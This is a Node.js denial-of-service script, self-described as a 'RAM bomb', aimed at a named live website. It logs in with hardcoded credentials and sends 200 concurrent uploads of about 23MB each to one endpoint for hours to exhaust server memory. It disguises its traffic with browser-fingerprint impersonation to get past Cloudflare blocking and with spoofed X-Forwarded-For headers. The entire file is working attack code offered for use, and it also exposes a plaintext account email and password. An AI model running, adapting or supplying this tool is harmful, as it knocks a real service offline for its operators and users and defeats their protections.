#!/usr/bin/env node
// RAM bomb: POST /api/me/contributions 2x10MB files + 3MB pad -> multer memoryStorage (~23MB/request)
// Spawns curl (Chrome JA3 via curl-impersonate) so Cloudflare does not 1010-block the upload.
// usage: node fill.mjs [-c conc] [-z dur]
import { spawn, execSync } from 'node:child_process';
import fs from 'node:fs';
import crypto from 'node:crypto';

const args = process.argv.slice(2);
let conc = 200;
let dur = 19800;
for (let i = 0; i < args.length; i++) {
  if (args[i] === '-c') conc = parseInt(args[++i], 10);
  else if (args[i] === '-z') dur = parseInt(args[++i], 10);
}

const WRAP = process.env.WRAP || 'curl';
const EMAIL = 'hafidzserang3@bx.id';
const PASS = 'SerangDong2026!!';
const CASE = '88620f78-583e-4c69-b4ad-b7c423da0b27';
const HOST = 'sampaimana.hallojanu.me';
const BOMB = '/tmp/bomb.bin';
let token = '';

function randIP() {
  return `${1 + (Math.random() * 223 | 0)}.${Math.random() * 256 | 0}.${Math.random() * 256 | 0}.${1 + (Math.random() * 254 | 0)}`;
}

function login() {
  try {
    const d = execSync(
      `${WRAP} -s --max-time 15 -X POST https://${HOST}/api/auth/login ` +
      `-H 'Content-Type: application/json' ` +
      `-d '${JSON.stringify({ email: EMAIL, password: PASS })}'`,
      { encoding: 'utf8', timeout: 20000, maxBuffer: 1024 * 1024 }
    );
    token = JSON.parse(d).data.accessToken;
  } catch {}
}

function buildBomb() {
  const bd = '----bx' + crypto.randomBytes(8).toString('hex');
  const parts = [];
  parts.push(Buffer.from(`--${bd}\r\nContent-Disposition: form-data; name="caseId"\r\n\r\n${CASE}\r\n`));
  parts.push(Buffer.from(`--${bd}\r\nContent-Disposition: form-data; name="description"\r\n\r\n${'x'.repeat(40)}\r\n`));
  for (let i = 0; i < 2; i++) {
    const f = Buffer.alloc(10 * 1024 * 1024);
    f.write('\xff\xd8\xff\xe0', 0, 'binary');
    crypto.randomFillSync(f, 4, f.length - 4);
    parts.push(Buffer.from(`--${bd}\r\nContent-Disposition: form-data; name="proofFiles"; filename="p${i}.jpg"\r\nContent-Type: image/jpeg\r\n\r\n`));
    parts.push(f);
    parts.push(Buffer.from('\r\n'));
  }
  const pad = Buffer.alloc(3 * 1024 * 1024, 0x78);
  parts.push(Buffer.from(`--${bd}\r\nContent-Disposition: form-data; name="extra"\r\n\r\n`));
  parts.push(pad);
  parts.push(Buffer.from('\r\n'));
  parts.push(Buffer.from(`--${bd}--\r\n`));
  fs.writeFileSync(BOMB, Buffer.concat(parts));
  return bd;
}

let ok = 0, err = 0, rl = 0;
const deadline = Date.now() + dur * 1000;

function upload(bd) {
  return new Promise((resolve) => {
    const xff = randIP();
    const p = spawn(WRAP, [
      '-s', '-o', '/dev/null', '--max-time', '90',
      '-X', 'POST', `https://${HOST}/api/me/contributions`,
      '-H', `Authorization: Bearer ${token}`,
      '-H', `Content-Type: multipart/form-data; boundary=${bd}`,
      '-H', `X-Forwarded-For: ${xff}`,
      '-H', 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36',
      '--data-binary', `@${BOMB}`,
    ]);
    p.on('close', (code) => {
      if (code === 0) ok++; else err++;
      resolve();
    });
    p.on('error', () => { err++; resolve(); });
  });
}

console.log(`fill conc=${conc} dur=${dur}s wrap=${WRAP} path=/api/me/contributions 2x10MB+3MBpad`);
await login();
const bd = buildBomb();
console.log(`token=${token.slice(0, 30)}... bomb=${fs.statSync(BOMB).size}B boundary=${bd}`);
// re-login periodically so token never expires mid-run (TTL 15min)
setInterval(login, 600000).unref();

let inflight = 0;
function pump() {
  while (inflight < conc && Date.now() < deadline) {
    inflight++;
    upload(bd).then(() => { inflight--; });
  }
}
pump();
let last = Date.now();
const t = setInterval(() => {
  pump();
  const now = Date.now();
  if (now - last > 30000) {
    console.log(`progress ok=${ok} err=${err} inflight=${inflight} remaining=${Math.round((deadline - now) / 1000)}s`);
    last = now;
  }
  if (now >= deadline && inflight === 0) {
    clearInterval(t);
    console.log(`done ok=${ok} err=${err}`);
    process.exit(0);
  }
}, 2000);